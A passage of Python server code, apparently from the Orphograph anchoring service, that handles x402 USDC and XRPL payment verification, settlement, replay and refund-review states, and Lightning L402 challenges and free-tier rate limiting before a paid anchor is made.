        if (bool(payload.get("private", False)) and not subscription_active
                and not pack_consumed and ln_payment_hash is None
                and x402.configured()):
            try:
                x402_held_private_owner = _x402_held_charge_owner(self.headers, payload)
            except x402.ClaimSetUnavailable as e:
                sys.stderr.write(f"[x402] settlement state unreadable (private pre-check): {e}\n")
                _json_response(self, 503, {
                    "error": "cannot read x402 settlement state",
                    "detail": "the payment ledger is unreadable",
                    "hint": "office-side fault: the office cannot read its "
                            "payment records right now. This request moved "
                            "no money and made no anchor; resubmit the "
                            "identical request shortly."})
                return
        if (bool(payload.get("private", False)) and not subscription_active
                and not x402_held_private_owner):
            _reject_private(self, pack_consumed, pack_token)
            return
        want_private = bool(payload.get("private", False))
        # x402 payment (server/x402.py): `PAYMENT-SIGNATURE` header (or the
        # legacy `X-PAYMENT`), a signed USDC-on-Base authorization for
        # exactly one anchor's price. Same rule as L402 above: the payment
        # must have LANDED before the anchor runs. The first cut verified
        # here and settled only after the anchor; verify() is side-effect
        # free (nothing is marked used until settle()), so every payload
        # that passed it got a real, publicly served receipt before any
        # USDC moved, and a settle() failure afterwards changed nothing.
        # Now: verify, settle, record the charge — all before the anchor. A
        # charged payment whose anchor then fails is HELD for the same
        # payload to redeem (the claim below is released, the charge is
        # not), never settled twice and never lost.
        x402_payload = None
        x402_requirements = None
        x402_payer = None
        x402_ident = None
        x402_paid = None   # the SettleResponse this anchor is paid by
        x402_state = None
        x402_charge_owner = ""   # owner_id recorded with the charge (held redemption)
        x402_recipient_recovery = False
        x402_on_xrpl = False     # paid with the optional XRPL accept (x402_xrpl.py)
        # Only an ARMED rail reads the header. Unarmed (production until the
        # founder sets a pay-to address) the header is ignored and every path
        # falls through exactly as before x402 existed; it used to build
        # requirements with an empty pay-to and call the public facilitator
        # for any request carrying the header (found live, 2026-09-30).
        if not pack_consumed and ln_payment_hash is None and x402.configured():
            try:
                x402_header = x402.parse_payment_header(self.headers)
            except ValueError as e:
                _json_response(self, 400, {"error": f"x402 payment rejected: {e}"})
                return
            if x402_header is not None:
                _x402_version, x402_payload = x402_header
                expected_resource = _anchor_resource_url(self.path)
                x402_accepted = x402_payload.get("accepted")
                x402_on_xrpl = x402_xrpl.is_xrpl_network(
                    x402_accepted.get("network") if isinstance(x402_accepted, dict) else None)
                x402_bind_extra = ()
                if delivery and x402_on_xrpl:
                    return _json_response(self, 400, {"error": "unquoted network"})
                if x402_on_xrpl:
                    # Optional XRPL accept (server/x402_xrpl.py): offered on
                    # the paid route only, and only while armed. Its terms
                    # are rebuilt from OUR config for the invoice the buyer
                    # names, which must be one this server minted.
                    if not paid_only:
                        _json_response(self, 400, {
                            "error": "x402 XRPL payments are accepted on /api/anchor/paid only"})
                        return
                    x402_requirements = (x402_xrpl.requirements_for(x402_accepted)
                                         if x402_xrpl.armed() else None)
                    if x402_requirements is None:
                        _json_response(self, 400, {
                            "error": "x402 payment does not match the quoted paid-anchor resource"})
                        return
                    x402_bind_extra = x402_xrpl.BIND_EXTRA
                else:
                    x402_requirements = x402.build_payment_requirements(expected_resource)
                resource_url, extra_url = _x402_resource_urls(x402_payload)
                if paid_only:
                    accepted = x402_payload.get("accepted")
                    # Compare the contract fields before calling the
                    # facilitator; leave genuine signature verification to it.
                    # Finding D3: `resource` is optional in a v2 payload and
                    # only a route hint here (the facilitator gets ours), so
                    # absent is fine and an equivalent URL (trailing slash,
                    # host case, default port) matches; another host or path
                    # is still refused. Addresses compare as the chain does.
                    if (_x402_version != 2 or x402_payload.get("x402Version") != 2
                            or (delivery and resource_url is None)
                            or not x402.resource_url_matches(resource_url, expected_resource)
                            or not x402.resource_url_matches(extra_url, expected_resource)
                            or not isinstance(accepted, dict)
                            or not isinstance(x402_payload.get("payload"), dict)):
                        _json_response(self, 400, {
                            "error": "x402 payment does not match the quoted paid-anchor resource"})
                        return
                    if not x402.accepted_matches(accepted, x402_requirements,
                                                 x402_bind_extra):
                        # Only exact, already-settled Base requests can
                        # recover after a recipient change. Never send old
                        # terms to the facilitator or accept new old-payee
                        # payments. Keep the original route and body binding.
                        authorization = x402_payload["payload"].get("authorization")
                        signed_to = (authorization.get("to")
                                     if isinstance(authorization, dict) else None)
                        base_recipient_changed = (
                            not x402_on_xrpl
                            and x402_requirements.get("network") == "eip155:8453"
                            and isinstance(signed_to, str)
                            and signed_to.lower() != x402_requirements["payTo"].lower()
                            and x402.accepted_matches(
                                accepted, {**x402_requirements, "payTo": signed_to},
                                x402_bind_extra))
                        previous_state = None
                        if base_recipient_changed:
                            try:
                                previous_state, _ = x402.settlement_state(
                                    x402.payment_identifier(x402_payload),
                                    x402.payment_digest(x402_payload),
                                    x402.request_digest(
                                        {"route": self.path, "body": payload}))
                            except x402.ClaimSetUnavailable:
                                _json_response(self, 503, {
                                    "error": "cannot read x402 settlement state",
                                    "hint": "Nothing was submitted by this retry. Do not sign "
                                            "a fresh authorization if the earlier outcome is uncertain."})
                                return
                        if previous_state not in ("held", "delivered"):
                            _json_response(self, 400, {
                                "error": "x402 payment does not match the quoted paid-anchor resource",
                                **({"hint": "If you already submitted this payment, contact support "
                                            "before signing a new authorization."}
                                   if base_recipient_changed else {})})
                            return
                        # Hold a process-local marker so a subsequent
                        # state lookup cannot send this old authorization
                        # to the facilitator, even if the ledger regresses.
                        x402_recipient_recovery = True
                elif any(hint is not None and x402.resource_url_matches(
                        hint, _anchor_resource_url(route))
                         for hint in (resource_url, extra_url) for route in (_PAID_ANCHOR_PATH, proofs.PAID)):
                    _json_response(self, 400, {
                        "error": "x402 payment is for the dedicated paid-anchor route"})
                    return
                x402_ident = x402.payment_identifier(x402_payload)
                # Two digests on every charge row. The signed payload's is
                # public on-chain once settled (EIP-3009 calldata), so it
                # binds nothing by itself. A held payment redeems — and the
                # receipt it bought is named — only for the identical
                # request body (review of 672be2f). That body is not secret
                # either once a receipt is shared (it is served publicly;
                # review of ca45f33), so the binding's guarantee is that a
                # redemption can only make the exact anchor the payer asked
                # for, filed under whoever it was charged for.
                x402_digest = x402.payment_digest(x402_payload)
                # The authorization nonce remains global across both routes.
                # Domain-separate new paid requests without invalidating any
                # legacy held charges or previously issued legacy receipts.
                x402_request_digest = x402.request_digest(
                    {"route": self.path, "body": payload} if paid_only else payload)
                try:
                    x402_state, x402_paid = x402.settlement_state(
                        x402_ident, x402_digest, x402_request_digest)
                except x402.ClaimSetUnavailable as e:
                    sys.stderr.write(f"[x402] settlement state unreadable: {e}\n")
                    _json_response(self, 503, {
                        "error": "cannot read x402 settlement state",
                        "detail": "the payment ledger is unreadable",
                        "hint": "office-side fault: the office cannot read its "
                                "payment records right now. This request moved "
                                "no money and made no anchor; resubmit the "
                                "identical request shortly."})
                    return
                if delivery and x402_state == "unpaid":
                    try:
                        x402_state, x402_paid = proof.recover(
                            x402_ident, x402_digest, x402_request_digest, x402_requirements, x402_payload)
                    except (OSError, ValueError, proofs.sqlite3.Error, x402.ClaimSetUnavailable):
                        return _json_response(self, 503, {"error": "settlement recovery unavailable",
                                                          "retry_same_authorization": True})
                if x402_recipient_recovery and x402_state not in ("held", "delivered"):
                    _json_response(self, 503, {
                        "error": "cannot confirm previously settled x402 payment",
                        "hint": "Nothing was submitted by this retry. Contact support before "
                                "signing a fresh authorization."})
                    return
                if delivery and x402_state in ("held", "delivered"):
                    if not self._proof_reserve(proof, x402_paid.get("payer"), x402_ident, existing=True):
                        return
                    if proof.receipt and not x402_paid.get("receipt_id"):
                        # The proof link survived but the delivery annotation did not.
                        # Reconcile it without issuing another anchor, even after boot
                        # released a claim whose annotation could not be appended.
                        try:
                            if not proofs.receipt_matches(proof.receipt, proof.commitment):
                                raise OSError("receipt unavailable")
                            if x402_state == "held" and not x402.claim(x402_payload)[0]:
                                raise OSError("claim busy")
                            x402.mark_delivered(x402_ident, proof.receipt)
                        except (OSError, ValueError, x402.ClaimSetUnavailable):
                            return _json_response(self, 503, {"error": "delivery recovery pending",
                                                              "retry_same_authorization": True})
                    if proof.receipt or x402_state == "delivered":
                        return self._proof_finish(proof, x402_paid.get("receipt_id") or proof.receipt, x402_paid, True)
                if x402_state == "delivered":
                    # Safe retry: the identical request (same signed payload,
                    # same body) whose payment already bought its anchor.
                    # Its first response may never have arrived, so it is
                    # answered with that same receipt, 200, in the shape a
                    # first paid anchor gets. Nothing runs: no verify(), no
                    # settle(), no claim, no anchor, no credit or free-tier
                    # budget is touched (this block is reached only with no
                    # pack consumed, and before the free-tier limiter).
                    replay = self._x402_replay_answer(
                        (x402_paid or {}).get("receipt_id") or "", x402_paid or {},
                        subscription_active=subscription_active,
                        subscriber_email=subscriber_email,
                        pack_consumed=pack_consumed, pack_remaining=pack_remaining)
                    if replay:
                        return
                if x402_state in ("delivered", "foreign"):
                    # Already bought its anchor and the receipt cannot be
                    # served to this caller (see _x402_replay_answer), or
                    # presented with a request that is not the one that paid
                    # ("foreign": anyone can rebuild the signed payload from
                    # the chain). One status and one error for both. Only the
                    # identical request ("delivered": both digests matched)
                    # is told the receipt id its payment bought.
                    bought = ((x402_paid or {}).get("receipt_id")
                              if x402_state == "delivered" else None)
                    _json_response(self, 401, {
                        "error": "x402 payment rejected: authorization already used",
                        "hint": "each signed authorization buys exactly one anchor, "
                                "for the request it paid for — sign a fresh one "
                                "for the next request.",
                        **({"receipt_id": bought} if bought else {})})
                    return
                if x402_state == "unpaid":
                    # Use the trusted route and our own declaration only at
                    # the facilitator boundary, after contract and replay
                    # checks over the original payment and request.
                    facilitator_payload = (
                        x402.paid_anchor_facilitator_payload(x402_payload, expected_resource)
                        if paid_only else x402_payload)
                    if delivery:
                        facilitator_payload.pop("extensions", None)
                        facilitator_payload["resource"] = {"url": expected_resource,
                            "description": "One advisory delivery check and record anchor",
                            "mimeType": "application/json"}
                    # Finding D1: an identical resubmission of a payment whose
                    # settle() answered settlement_pending skips verify() and
                    # resends the same settle request. verify() would refuse
                    # it (a broadcast authorization's nonce is spent) and turn
                    # a transfer that may have landed into "rejected, sign a
                    # new one"; the facilitator reconciles it on settle.
                    try:
                        x402_pending = x402.pending_settlement(
                            x402_ident, x402_digest, x402_request_digest)
                    except x402.ClaimSetUnavailable as e:
                        sys.stderr.write(f"[x402] settlement state unreadable: {e}\n")
                        _json_response(self, 503, {
                            "error": "cannot read x402 settlement state",
                            "detail": "the payment ledger is unreadable",
                            "hint": "office-side fault: no anchor was made; resubmit "
                                    "the identical request shortly and do not sign "
                                    "a fresh authorization."})
                        return
                    try:
                        x402_refund = x402.refund_owed_record(
                            x402_ident, x402_digest, x402_request_digest)
                    except x402.ClaimSetUnavailable as e:
                        sys.stderr.write(f"[x402] settlement state unreadable: {e}\n")
                        _json_response(self, 503, {
                            "error": "cannot read x402 settlement state",
                            "detail": "the payment ledger is unreadable",
                            "hint": "office-side fault: no anchor was made; resubmit "
                                    "the identical request shortly and do not sign "
                                    "a fresh authorization."})
                        return
                    if x402_refund is not None:
                        # Identical retry of a broadcast flagged for office review.
                        # Do not call the facilitator again.
                        _json_response(self, 503, _x402_refund_review_body(
                            x402_refund.get("tx_hash"),
                            x402_refund.get("network") or x402_requirements["network"],
                            recorded=True))
                        return
                    if (x402_on_xrpl and x402_pending is None and x402_xrpl.invoice_problem(
                            x402_requirements["extra"]["invoiceId"])):
                        # A fresh payment on an XRPL invoice past its window:
                        # nothing was submitted, so quote again (a held or
                        # pending payment never reaches this check).
                        required = x402.build_payment_required_body(
                            expected_resource, error="x402 XRPL invoice expired", paid_only=True)
                        _json_response(self, 402, {
                            **required,
                            "hint": "this invoice's window has passed and nothing was "
                                    "submitted. Sign a new payment for a fresh invoice "
                                    "from this challenge."},
                            headers=((x402.PAYMENT_REQUIRED_HEADER,
                                      x402.encode_payment_required_header(required)),))
                        return
                    try:
                        verify_result = (
                            x402.pending_verify_result(x402_pending) if x402_pending is not None
                            else x402.verify(facilitator_payload, x402_requirements))
                    except x402.FacilitatorUnavailable as e:
                        if _x402_had_earlier_attempt(x402_ident):
                            _json_response(self, 503, {
                                "error": "cannot verify x402 payment",
                                "detail": f"the payment facilitator is unreachable: {e}",
                                "x402_earlier_attempt": True,
                                "hint": "office-side fault; " + _X402_EARLIER_ATTEMPT_HINT})
                            return
                        _json_response(self, 503, {
                            "error": "cannot verify x402 payment",
                            "detail": f"the payment facilitator is unreachable: {e}",
                            "hint": "office-side fault: the payment facilitator did "
                                    "not answer. This request moved no money and "
                                    "made no anchor; resubmit the identical request "
                                    "shortly. If your wallet shows an earlier "
                                    "transfer for this authorization, contact "
                                    "support with its transaction id first."})
                        return
                    except x402.FacilitatorError as e:
                        _json_response(self, 502, {
                            "error": "x402 facilitator returned an unexpected answer",
                            "detail": str(e)})
                        return
                    if not verify_result.get("isValid"):
                        # After a settle() that got no answer, the network's
                        # refusal can arrive HERE (a spent nonce, a wallet
                        # the landed transfer drained), not at settle().
                        if _x402_had_earlier_attempt(x402_ident):
                            _json_response(self, 402, {
                                "error": "x402 payment rejected",
                                "invalid_reason": verify_result.get("invalidReason"),
                                "x402_earlier_attempt": True,
                                "hint": _X402_EARLIER_ATTEMPT_HINT})
                            return
                        _json_response(self, 402, {
                            "error": "x402 payment rejected",
                            "invalid_reason": verify_result.get("invalidReason"),
                            "hint": "the payload did not verify against the current "
                                    "price, so this request moved no money and made "
                                    "no anchor. Request a fresh challenge and sign a "
                                    "new authorization; if your wallet shows an "
                                    "earlier transfer for this authorization, contact "
                                    "support with its transaction id first."})
                        return
                    x402_payer = verify_result.get("payer")
                    if delivery and not self._proof_reserve(proof, x402_payer, x402_ident):
                        return
                    pending_recorded = x402_pending is not None
                    recorded_pending_tx = (x402_pending or {}).get("tx_hash")

                    def remember_pending(result: dict) -> bool:
                        nonlocal pending_recorded, recorded_pending_tx
                        tx = result.get("transaction")
                        if pending_recorded and recorded_pending_tx == tx:
                            return True
                        try:
                            x402.record_attempt(
                                ident=x402_ident, digest=x402_digest,
                                amount_atomic=x402_requirements["amount"],
                                asset_addr=x402_requirements["asset"],
                                network_id=x402_requirements["network"],
                                payer=result.get("payer") or x402_payer,
                                request_digest=x402_request_digest, tx_hash=tx,
                                reason=x402.SETTLEMENT_PENDING)
                        except OSError as e:
                            sys.stderr.write(f"[x402] pending attempt row not written: {e}\n")
                            return False
                        recorded_pending_tx = tx
                        pending_recorded = True
                        return True

                    # Settle NOW. A facilitator that does not answer leaves
                    # the on-chain outcome unknown: an audit-only attempt
                    # row is written (settled=false; it never counts as a
                    # charge and never blocks the retry). A refusal is
                    # recorded the same way (settled=false, the network's
                    # reason); it counts for nothing and the same payload
                    # may try again.
                    try:
                        x402_paid = x402.settle(
                            facilitator_payload, x402_requirements, pending=x402_pending,
                            remember_pending=remember_pending)
                    except x402.FacilitatorUnavailable as e:
                        # The transfer may or may not have landed. The
                        # attempt is recorded (it counts for nothing as
                        # payment) so a later refusal of this authorization
                        # as "used" is not answered as if nothing had ever
                        # been asked of the network.
                        try:
                            x402.record_attempt(
                                ident=x402_ident, digest=x402_digest,
                                amount_atomic=x402_requirements["amount"],
                                asset_addr=x402_requirements["asset"],
                                network_id=x402_requirements["network"],
                                payer=x402_payer, request_digest=x402_request_digest)
                        except OSError as e2:
                            sys.stderr.write(f"[x402] attempt row not written: {e2}\n")
                        _json_response(self, 503, {
                            "error": "cannot settle x402 payment",
                            "detail": f"the payment facilitator did not answer "
                                      f"the settlement call: {e}",
                            "hint": "office-side fault; no anchor was made. Whether "
                                    "the transfer landed is unknown: resubmit the "
                                    "identical payload. If the network then refuses "
                                    "it as used, your wallet shows whether the "
                                    "transfer to the pay-to address happened; "
                                    "contact support with it before signing a "
                                    "fresh authorization."})
                        return
                    except x402.FacilitatorError as e:
                        # Finding D1: the facilitator answered settle() with
                        # something unexpected. Whether it broadcast the
                        # transfer is unknown, so this is recorded like the
                        # no-answer case above (audit only, never a charge)
                        # and the buyer is told to resubmit, not to re-sign.
                        try:
                            x402.record_attempt(
                                ident=x402_ident, digest=x402_digest,
                                amount_atomic=x402_requirements["amount"],
                                asset_addr=x402_requirements["asset"],
                                network_id=x402_requirements["network"],
                                payer=x402_payer, request_digest=x402_request_digest,
                                reason=x402.UNEXPECTED_ANSWER_REASON)
                        except OSError as e2:
                            sys.stderr.write(f"[x402] attempt row not written: {e2}\n")
                        _json_response(self, 502, {
                            "error": "x402 facilitator returned an unexpected answer",
                            "detail": str(e),
                            "x402_earlier_attempt": True,
                            "hint": "office-side fault; no anchor was made. Whether "
                                    "the transfer landed is unknown: resubmit the "
                                    "identical payload, and check your wallet for a "
                                    "transfer to the pay-to address before signing a "
                                    "fresh authorization."})
                        return
                    refund_review = x402_paid.pop("refundReview", False)
                    if x402.is_settlement_pending(x402_paid):
                        # Finding D1: settlement_pending is NON-terminal (x402
                        # v2 spec section 9; CDP settlement-pending guide). The
                        # transfer was broadcast and may still confirm; settle()
                        # already resent it once. Record the attempt with its
                        # transaction, make no anchor, and answer retryable:
                        # the identical resubmission resends the same settle
                        # request (pending_settlement above) and is delivered
                        # once it confirms. Never a 402 (that asks for a new
                        # payment, which can charge twice) and never a 502.
                        pending_tx = x402_paid.get("transaction")
                        if not remember_pending(x402_paid):
                            _json_response(self, 503, {
                                "error": "x402 settlement pending but could not be recorded",
                                "x402_settlement_pending": True,
                                "x402_transaction": pending_tx,
                                "x402_network": x402_requirements["network"],
                                "hint": "No anchor was made. Keep the transaction id and contact "
                                        "support before resubmitting or signing a fresh authorization."})
                            return
                        _json_response(self, 503, {
                            "error": "x402 settlement pending",
                            "x402_settlement_pending": True,
                            "x402_transaction": pending_tx,
                            "x402_network": x402_paid.get("network") or x402_requirements["network"],
                            "retry_after_seconds": _X402_PENDING_RETRY_SEC,
                            "hint": "the transfer was broadcast but its confirmation was "
                                    "not seen yet. No anchor was made. Resubmit the "
                                    "identical request (same payment payload, same body) "
                                    "after the retry delay; it is delivered once the "
                                    "transfer confirms. If it remains unresolved, contact support "
                                    "with the transaction id. Do not sign a fresh "
                                    "authorization while this transaction is pending."},
                            headers=(("Retry-After", str(_X402_PENDING_RETRY_SEC)),))
                        return
                    if refund_review and not x402_paid.get("success"):
                        # This failure names the original broadcast, but is
                        # not proof that funds moved or a refund is owed.
                        tx = x402_paid.get("transaction")
                        network_id = x402_requirements["network"]
                        recorded = True
                        try:
                            x402.record_settlement(
                                ident=x402_ident, receipt_id="",
                                amount_atomic=x402_requirements["amount"],
                                asset_addr=x402_requirements["asset"],
                                network_id=x402_requirements["network"],
                                tx_hash=tx if isinstance(tx, str) else None,
                                payer=x402_paid.get("payer") or x402_payer,
                                settled=False, reason=x402.REFUND_OWED,
                                digest=x402_digest, request_digest=x402_request_digest)
                        except OSError as e2:
                            recorded = False
                            sys.stderr.write(f"[x402] refund-review row not written: {e2}\n")
                        _json_response(self, 503, _x402_refund_review_body(
                            tx if isinstance(tx, str) else None, network_id, recorded=recorded))
                        return
                    try:
                        x402.record_settlement(
                            ident=x402_ident,
                            receipt_id="",
                            amount_atomic=x402_requirements["amount"],
                            asset_addr=x402_requirements["asset"],
                            network_id=x402_requirements["network"],
                            tx_hash=x402_paid.get("transaction"),
                            payer=x402_paid.get("payer") or x402_payer,
                            settled=bool(x402_paid.get("success")),
                            reason=x402_paid.get("errorReason") or "",
                            digest=x402_digest,
                            request_digest=x402_request_digest,
                            # Only a subscriber's id: a held private redemption
                            # files the receipt under it. Anyone else's account
                            # is never linked to an on-chain payment (review of
                            # d9d95e9).
                            owner_id=(auth.email_id(subscriber_email)
                                      if subscription_active and subscriber_email else ""),
                        )
                    except OSError as e:
                        # The one row that proves the charge could not be
                        # written. For a refusal that row was audit only,
                        # so the 402 below still stands. For a SUCCESS the
                        # money has moved and the office holds no record of
                        # it: no anchor is made on a charge that cannot be
                        # held or redeemed, and the answer carries the
                        # transaction id, which is the customer's proof.
                        sys.stderr.write(f"[x402] settlement row not written "
                                         f"(settled={bool(x402_paid.get('success'))}): {e}\n")
                        if x402_paid.get("success"):
                            if delivery:
                                try:
                                    proof.backup(x402_ident, x402_digest, x402_request_digest,
                                                 x402_requirements, x402_paid.get("payer") or x402_payer,
                                                 x402_paid.get("transaction"))
                                except (OSError, ValueError, proofs.sqlite3.Error):
                                    pass  # Neither store is available. Preserve the support path.
                                else:
                                    return _json_response(self, 503, {
                                        "error": "payment settled, charge record pending",
                                        "x402_transaction": x402_paid.get("transaction"),
                                        "retry_same_authorization": True})
                            x402.note_unrecorded_settlement(x402_ident)
                            _json_response(self, 503, {
                                "error": "x402 payment settled but could not be recorded",
                                "detail": "the payment ledger is unwritable",
                                "x402_transaction": x402_paid.get("transaction"),
                                "hint": "office-side fault; the transfer landed but "
                                        "no anchor was made. Keep the transaction id "
                                        "and contact support with it; the network "
                                        "will refuse this authorization if resubmitted."})
                            return
                    if not x402_paid.get("success"):
                        if _x402_had_earlier_attempt(x402_ident):
                            _json_response(self, 402, {
                                "error": "x402 payment rejected: settlement failed",
                                "settle_reason": x402_paid.get("errorReason"),
                                "x402_earlier_attempt": True,
                                "hint": _X402_EARLIER_ATTEMPT_HINT})
                            return
                        if delivery:
                            try:
                                proof.refused()
                            except (OSError, proofs.sqlite3.Error):
                                return _json_response(self, 503, {"error": "reservation unavailable"})
                        # Said of THIS call only. The office cannot know every
                        # earlier call (a disk that failed to record one is
                        # exactly the case it cannot see), so the answer
                        # never claims the customer was never charged.
                        _json_response(self, 402, {
                            "error": "x402 payment rejected: settlement failed",
                            "settle_reason": x402_paid.get("errorReason"),
                            "hint": "the network refused this settlement, so this "
                                    "request moved no money and made no anchor. "
                                    "Resubmit the same payload, or sign a fresh one; "
                                    "if your wallet shows an earlier transfer for this "
                                    "authorization, contact support with its "
                                    "transaction id first."})
                        return
                    # Settled, and its charge row is on disk (a ledger write
                    # failure returned the 503 above). Only now, and only on
                    # this first-charge path (never a held redemption or a
                    # replay, which charged nothing), is the payment booked
                    # in Stripe when ORPHO_X402_STRIPE_RECORD=1. Background
                    # thread: the money already moved, so Stripe being slow
                    # or down must never delay or fail the anchor it paid
                    # for; a failure stays pending and is retried at boot.
                    if x402.stripe_record_enabled() and not x402_on_xrpl:
                        try:
                            x402.stripe_record_settlement(
                                ident=x402_ident,
                                tx_hash=x402_paid.get("transaction"),
                                amount_atomic=x402_requirements["amount"],
                                network_id=x402_requirements["network"],
                                payer=x402_paid.get("payer") or x402_payer)
                        except Exception as e:  # recording must not cost the anchor
                            sys.stderr.write(f"[x402] stripe record not started "
                                             f"({type(e).__name__})\n")
                else:
                    # "held": charged earlier, anchor still owed. No second
                    # verify() or settle() — a spent nonce can only fail
                    # there, and the money was collected once already.
                    x402_payer = x402_paid.get("payer")
                    try:
                        x402_charge_owner = x402.charge_owner(x402_ident)
                    except x402.ClaimSetUnavailable as e:
                        sys.stderr.write(f"[x402] charge owner unreadable: {e}\n")
                        _json_response(self, 503, {
                            "error": "cannot read x402 settlement state",
                            "detail": "the payment ledger is unreadable",
                            "hint": "office-side fault; no anchor was made. The "
                                    "payment is held — resubmit the identical request."})
                        return
        if paid_only and x402_payload is None:
            # An empty header is not an unpaid probe; configuration also may
            # have changed while handling this request. Never fall back.
            _json_response(self, 400, {"error": "missing x402 v2 payment payload"})
            return
        # A held redemption is filed under whoever the charge was made for,
        # and its receipt email and webhook go only to that identity when it
        # presents the request itself (or to a notify_email in the paid body)
        # — never to whoever else presents the identical request (review
        # of ca45f33: a second subscriber redeemed a victim's held private
        # payment and owned the receipt; a subscriber redeeming an anonymous
        # payer's held payment had their own address filed on it).
        x402_redeeming_held = x402_state == "held"
        x402_redeemer_is_payer = (not x402_redeeming_held) or bool(
            x402_charge_owner and subscriber_email
            and auth.email_id(subscriber_email) == x402_charge_owner)
        if (not pack_consumed and not subscription_active and ln_payment_hash is None
                and x402_payload is None):
            allowed, retry_after = _anchor_limiter.check(self._client_key())
            # Our own pages and our own shipped clients keep the classic 429
            # they handle; an agent or any other client gets the x402
            # challenge (see _x402_classic_caller).
            if not allowed and x402.configured() and not _x402_classic_caller(self):
                # x402 challenge: agents past the free tier can pay cents in
                # USDC for one anchor, no account, no invoice round-trip —
                # the standard the strategic plan is built around. Tried
                # before the L402 challenge below since it needs no upstream
                # call to build (the price/asset/pay-to are all local
                # config), so it never fails the way an invoice-creation
                # call can.
                resource_url = f"{os.environ.get('SITE_URL', 'https://orphograph.com').rstrip('/')}/api/anchor"
                required = x402.build_payment_required_body(
                    resource_url, error="free-tier limit reached: pay for this anchor with x402, "
                                        "or wait for the limit to reset")
                retry_seconds = int(retry_after) + 1
                # The body is the PaymentRequired object plus what the classic
                # 429 says, so a caller that does not speak x402 (an SDK, a
                # script) still learns the limit and when to retry.
                body = json.dumps({
                    **required,
                    "limit_per_day": ANCHOR_RATE_CAPACITY,
                    "retry_after_seconds": retry_seconds,
                    "hint": "Buy a Pack or subscribe to skip rate limits, or pay for this "
                            "one anchor with x402 (USDC"
                            + (", test network for now)." if x402.is_testnet() else " on Base)."),
                }).encode("utf-8")
                self.send_response(402)
                self.send_header("Content-Type", "application/json; charset=utf-8")
                self.send_header(x402.PAYMENT_REQUIRED_HEADER, x402.encode_payment_required_header(required))
                self.send_header("Retry-After", str(retry_seconds))
                self.send_header("Cache-Control", "no-store")
                self.send_header("Content-Length", str(len(body)))
                _security_headers(self)
                self.end_headers()
                self.wfile.write(body)
                return
            if (not allowed and lightning.configured()
                    and _ln_invoice_limiter.check(f"ln-invoice:{self._client_key()}")[0]):
                # L402 challenge: agents past the free tier can pay sats for
                # one anchor, no account. Falls back to the classic 429 when
                # Lightning isn't armed, so behavior is unchanged until then,
                # and also once this client has used its invoice budget: each
                # challenge is a fresh upstream invoice, so it must not be
                # free to ask for one per request.
                ok, inv = lightning.create_invoice(
                    lightning.PRICE_SATS, "orphograph anchor")
                if not ok:
                    # Falls through to the plain 429 below, which used to
                    # happen silently; the backend's words are for the log.
                    sys.stderr.write(f"[ln] invoice creation failed (anchor challenge): {inv}\n")
                else:
                    macaroon = lightning.mint_macaroon(
                        inv["payment_hash"], lightning.PRICE_SATS)
                    self.send_response(402)
                    self.send_header("Content-Type", "application/json; charset=utf-8")
                    self.send_header(
                        "WWW-Authenticate",
                        f'L402 token="{macaroon}", invoice="{inv["bolt11"]}"')
                    body = json.dumps({
                        "error": "payment required",
                        "price_sats": lightning.PRICE_SATS,
                        "invoice": inv["bolt11"],
                        "macaroon": macaroon,
                        "how": "pay the invoice, then retry with "
                               "Authorization: L402 <macaroon>:<preimage_hex>",
                        "free_tier_retry_after_seconds": int(retry_after) + 1,
                    }).encode("utf-8")
                    self.send_header("Content-Length", str(len(body)))
                    _security_headers(self)
                    self.end_headers()
                    self.wfile.write(body)
                    return
            if not allowed:
                Handler._record_demand(self,
                    "free_limit_reached", auth_path="free", surface="single",
                    outcome="limited")
                _send_rate_limited(self, int(retry_after) + 1, {
                    "error": "rate limit exceeded",
                    "retry_after_seconds": int(retry_after) + 1,
                    "limit_per_day": ANCHOR_RATE_CAPACITY,
                    "hint": "Buy a Pack to anchor without rate limits.",
                })
                return
        hash_hex = proof.commitment if delivery else payload.get("hash_hex", "")
        sha512_hex = payload.get("sha512_hex")
        client_label = payload.get("client_label")
        notify_email = payload.get("notify_email")
        # Attestation + metadata: any caller can submit these. The engine
        # sanitizes (allowlist + size caps); unknown fields are dropped.
        attestation = payload.get("attestation") if isinstance(payload.get("attestation"), dict) else None
        metadata = payload.get("metadata") if isinstance(payload.get("metadata"), dict) else None
        # Hardware attestation: a device-resident-key signature over the
        # anchored hash (docs/HARDWARE_ATTESTATION_SPIKE.md). The engine
        # strictly validates shape + hash binding and rejects the whole
        # record on any violation; absent field changes nothing.
        hardware_attestation, _handled = self._optional_typed(
            payload, "hardware_attestation", dict, "an object")
        if _handled:
            return
        # ZK provenance proof (schnorr-zk-pok-v1 / snark-exec-v1): the engine
        # sanitizer recomputes every hash binding and rejects the whole
        # record on any violation. This passthrough was MISSING from the
        # HTTP surface until 2026-08-04 — engine-level tests all passed
        # while the field silently vanished on the wire.
        zk_proof, _handled = self._optional_typed(payload, "zk_proof", dict, "an object")
        if _handled:
            return
        # Optional C2PA manifest hash — the engine validates shape before
        # accepting. Coexistence-first: an Orphograph receipt can reference
        # a C2PA manifest hash so verifiers see both attestations.
        c2pa_manifest_hash, _handled = self._optional_typed(
            payload, "c2pa_manifest_hash", str, "a string")
        if _handled:
            return
        if isinstance(client_label, str):
            client_label = client_label[:200]
        else:
            client_label = None
        if sha512_hex is not None and not isinstance(sha512_hex, str):
            sha512_hex = None
        # Tag the anchor source so the expiry worker can distinguish free vs paid.
        # Pack tokens are bearer credentials so we record only a short prefix.
        if pack_consumed:
            source = f"pack:{pack_token[:8]}"
        elif ln_payment_hash is not None:
            source = f"ln:{ln_payment_hash[:10]}"
        elif x402_payload is not None:
            # Settled before we got here. `payer` came from the facilitator's
            # own answer (or the recorded charge, for a held payment being
            # redeemed), not from the (untrusted) request.
            source = "x402:delivery" if delivery else f"x402:{(x402_payer or 'unknown')[:10]}"
        elif api_key_active:
            source = f"api:{api_key[:10]}"
        elif subscription_active:
            # HMAC-derived identifier — an attacker with only disk access
            # cannot dictionary-attack receipts→email without also stealing
            # the per-installation HMAC secret.
            source = "sub:" + auth.email_id(subscriber_email)
        else:
            source = "free"
        # Atomic single-use claim, as late as possible but strictly BEFORE
        # the anchor. Late so that every rejection above costs the customer
        # nothing; before, so the credential can never buy two anchors. If
        # anchoring then fails we release it, so a server-side error does not
        # eat a payment.
        if ln_payment_hash is not None:
            try:
                if not lightning.claim(ln_payment_hash):
                    _json_response(self, 401, {
                        "error": "L402 rejected: credential already spent",
                        "hint": "each payment buys exactly one anchor — "
                                "request a new quote at POST /api/ln/quote"})
                    return
            except lightning.SpentSetUnavailable as e:
                _json_response(self, 503, {
                    "error": "cannot claim L402 credential",
